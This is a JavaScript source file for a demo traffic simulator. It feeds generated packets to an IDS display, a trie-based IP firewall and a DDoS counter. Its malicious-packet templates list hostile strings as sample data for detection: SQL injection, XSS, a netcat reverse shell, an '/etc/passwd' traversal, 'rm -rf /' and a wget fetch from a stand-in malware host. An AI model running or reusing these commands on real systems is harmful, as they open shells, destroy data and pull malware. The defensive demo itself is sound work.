/**
 * Traffic Simulator Service
 * Generates realistic network traffic for IDS and Firewall
 */

const { Trie } = require('../engines/trieEngine');
const { SlidingWindowCounter } = require('../engines/slidingWindowEngine');

class TrafficSimulator {
    constructor(io) {
        this.io = io;
        this.isRunning = false;

        // Engines
        this.trie = new Trie();
        this.ddosEngine = new SlidingWindowCounter(60000, 30); // 60s window, 30 req threshold (Lowered for demo)
        this.demoAttackMode = false;

        // Initialize Trie rules
        this.trie.insertRule('185.234', 'BLOCK', { reason: 'Known attack source' });
        this.trie.insertRule('91.121', 'BLOCK', { reason: 'Suspicious region' });
        this.trie.insertRule('23.45', 'BLOCK', { reason: 'Botnet subnet' });
        this.trie.insertRule('10.0.0', 'BLOCK', { reason: 'Internal restricted' });
        this.trie.insertRule('8.8.8.8', 'ALLOW', { reason: 'Google DNS' });
        this.trie.insertRule('1.1.1.1', 'ALLOW', { reason: 'Cloudflare DNS' });

        // Packet templates
        this.normalPackets = [
            { content: 'GET /home HTTP/1.1', protocol: 'HTTP', type: 'normal' },
            { content: 'GET /api/users HTTP/1.1', protocol: 'HTTP', type: 'normal' },
            { content: 'POST /login HTTP/1.1', protocol: 'HTTP', type: 'normal' },
            { content: 'GET /profile/settings', protocol: 'HTTP', type: 'normal' },
            { content: 'DNS QUERY google.com', protocol: 'DNS', type: 'normal' },
            { content: 'DNS QUERY cdn.example.com', protocol: 'DNS', type: 'normal' },
            { content: 'TLS HANDSHAKE v1.3', protocol: 'TLS', type: 'normal' },
            { content: 'SMTP HELO mail.corp.local', protocol: 'SMTP', type: 'normal' },
        ];

        this.maliciousPackets = [
            { content: "SELECT * FROM users WHERE id='' OR '1'='1'", protocol: 'HTTP', type: 'SQL_INJECTION', severity: 'HIGH' },
            { content: "<script>document.cookie</script>", protocol: 'HTTP', type: 'XSS', severity: 'HIGH' },
            { content: "nc -e /bin/sh 10.0.0.1 4444", protocol: 'TCP', type: 'SHELL_EXEC', severity: 'CRITICAL' },
            { content: "../../../../etc/passwd", protocol: 'HTTP', type: 'PATH_TRAVERSAL', severity: 'MEDIUM' },
            { content: "rm -rf / --no-preserve-root", protocol: 'SSH', type: 'DESTRUCTIVE_CMD', severity: 'CRITICAL' },
            { content: "UNION SELECT password FROM admin", protocol: 'HTTP', type: 'SQL_INJECTION', severity: 'HIGH' },
            { content: "eval(atob('YWxlcnQoMSk='))", protocol: 'HTTP', type: 'CODE_INJECTION', severity: 'HIGH' },
            { content: "wget http://malware.bad/trojan.sh", protocol: 'HTTP', type: 'MALWARE_DOWNLOAD', severity: 'CRITICAL' },
        ];

        // IP pools
        this.internalIPs = [
            '192.168.1.10', '192.168.1.25', '192.168.1.100',
            '10.0.0.5', '10.0.0.12', '10.0.0.50',
            '172.16.0.10', '172.16.0.22', '172.16.4.7'
        ];

        this.externalIPs = [
            '8.8.8.8', '1.1.1.1', '208.67.222.222', // Known good
            '185.234.72.12', '91.121.45.67', '23.45.67.89', // Suspicious
            '45.33.32.156', '104.131.0.69' // Neutral
        ];

        this.blockedSubnets = ['185.234', '91.121', '23.45'];

        // Main traffic loop
        this.timer = setInterval(() => {
            if (this.isRunning) {
                this.generatePacket();
            }
        }, 1500);

        // Stats & Monitoring
        this.stats = {
            totalPackets: 0,
            threats: 0,
            blocked: 0,
            allowed: 0,
            requestsPerSecond: 0
        };

        this.recentAlerts = [];
        this.recentDecisions = [];
        this.trafficHistory = []; // Buffer of req counts per sec

        // RPS Calculator - runs every second
        this.rpsTimer = setInterval(() => {
            const now = Date.now();
            const oneSecAgo = now - 1000;

            // Count packets in last second
            let rps = this.trafficHistory.filter(t => t > oneSecAgo).length;

            // DEMO ATTACK INJECTION: 
            // If in demo mode, force spikes to ensure RPS > baseline * 4 and low entropy
            if (this.demoAttackMode) {
                const attackers = ['192.168.1.100', '192.168.1.101'];
                for (let i = 0; i < 60; i++) { // Injecting 60 extra reqs/sec
                    const ip = attackers[i % 2];
                    this.ddosEngine.addRequest(ip, { demo: true });
                    this.trafficHistory.push(now);
                }
                rps += 60;
            }

            this.stats.requestsPerSecond = rps;

            // Cleanup history older than 60s
            this.trafficHistory = this.trafficHistory.filter(t => t > now - 60000);

            // Emit stats for DDoS graph
            if (this.isRunning) {
                const fullStatus = this.ddosEngine.getStatus();

                // UNIFY: Sync Engine Status with Global Simulation Mode
                const simulationService = require('./simulationService');
                let targetMode = 'NORMAL';
                if (fullStatus.status === 'ATTACK' || fullStatus.status === 'CONFIRMED') {
                    targetMode = 'CRITICAL_FAILURE';
                } else if (fullStatus.status === 'SUSPICIOUS') {
                    targetMode = 'ATTACK_SURGE';
                }

                if (simulationService.mode !== targetMode) {
                    simulationService.setMode(targetMode);
                    this.io.emit('simulation:mode', targetMode);
                }

                this.io.emit('ddos:update', {
                    ...fullStatus,
                    currentRequests: rps,
                    threshold: this.ddosEngine.threshold,
                    utilizationPercent: (rps / this.ddosEngine.threshold) * 100
                });
            }
        }, 1000);
    }

    setSocketHandlers(socket) {
        socket.on('simulation:start_ddos', () => {
            console.log("🔥 DEMO_ATTACK: Starting concentrated high-volume attack...");
            this.demoAttackMode = true;
            this.ddosEngine.updateDemoMode(true);
            this.io.emit('simulation:ddos_active', true);
        });

        socket.on('simulation:stop_ddos', () => {
            console.log("🌊 DEMO_ATTACK: Stopping attack. Entering recovery phase...");
            this.demoAttackMode = false;
            this.ddosEngine.updateDemoMode(false);
            this.io.emit('simulation:ddos_active', false);
        });
    }

    start() {
        if (this.isRunning) return;
        this.isRunning = true;
        this.trafficLoop();
    }

    stop() {
        this.isRunning = false;
    }

    trafficLoop() {
        if (!this.isRunning) return;

        // Generate packet every 800-1500ms
        const interval = 800 + Math.random() * 700;

        setTimeout(() => {
            this.generatePacket();
            this.trafficLoop();
        }, interval);
    }

    generatePacket() {
        // 80% normal, 20% malicious
        const isMalicious = Math.random() < 0.2;
        const packetPool = isMalicious ? this.maliciousPackets : this.normalPackets;
        const packet = packetPool[Math.floor(Math.random() * packetPool.length)];

        // Generate source IP
        const sourceIP = Math.random() < 0.7
            ? this.internalIPs[Math.floor(Math.random() * this.internalIPs.length)]
            : this.externalIPs[Math.floor(Math.random() * this.externalIPs.length)];

        const fullPacket = {
            id: Date.now() + Math.random(),
            timestamp: new Date().toISOString(),
            sourceIP,
            ...packet
        };

        // Record traffic for RPS calculation
        this.trafficHistory.push(Date.now());

        this.stats.totalPackets++;

        // Emit for IDS
        this.io.emit('traffic:packet', fullPacket);

        // Process through firewall
        this.processFirewall(fullPacket);

        // Process through IDS if malicious
        if (isMalicious) {
            this.processIDS(fullPacket);
        }
    }

    processIDS(packet) {
        const alert = {
            id: Date.now() + Math.random(),
            timestamp: new Date().toISOString(),
            type: packet.type,
            severity: packet.severity,
            content: packet.content,
            sourceIP: packet.sourceIP,
            protocol: packet.protocol
        };

        this.stats.threats++;
        this.recentAlerts.unshift(alert);
        this.recentAlerts = this.recentAlerts.slice(0, 50);

        this.io.emit('ids:alert', alert);
    }

    processFirewall(packet) {
        // Use Trie checkIP for prefix matching
        const checkResult = this.trie.checkIP(packet.sourceIP);
        const isBlocked = checkResult.result === 'BLOCK';

        const decision = {
            id: Date.now() + Math.random(),
            timestamp: new Date().toISOString(),
            ip: packet.sourceIP,
            protocol: packet.protocol,
            action: checkResult.result,
            reason: checkResult.matchedRule ? checkResult.matchedRule.metadata.reason : 'No matching rule (Default Allow)',
            traversalSteps: checkResult.traversalSteps
        };

        if (isBlocked) {
            this.stats.blocked++;
        } else {
            this.stats.allowed++;
        }

        this.recentDecisions.unshift(decision);
        this.recentDecisions = this.recentDecisions.slice(0, 50);

        this.io.emit('firewall:decision', decision);

        // Forward to DDoS Engine
        this.processDDoS(packet);
    }

    processDDoS(packet) {
        const result = this.ddosEngine.addRequest(packet.sourceIP);
        // Authoritative update is now handled by rpsTimer to prevent overwriting state flags

        if (result.alert) {
            this.io.emit('ddos:alert', {
                timestamp: new Date().toISOString(),
                message: `High traffic detected from ${packet.sourceIP}`,
                stats: result
            });
        }
    }

    getStats() {
        return {
            stats: this.stats,
            recentAlerts: this.recentAlerts.slice(0, 10),
            recentDecisions: this.recentDecisions.slice(0, 10)
        };
    }
}

module.exports = TrafficSimulator;
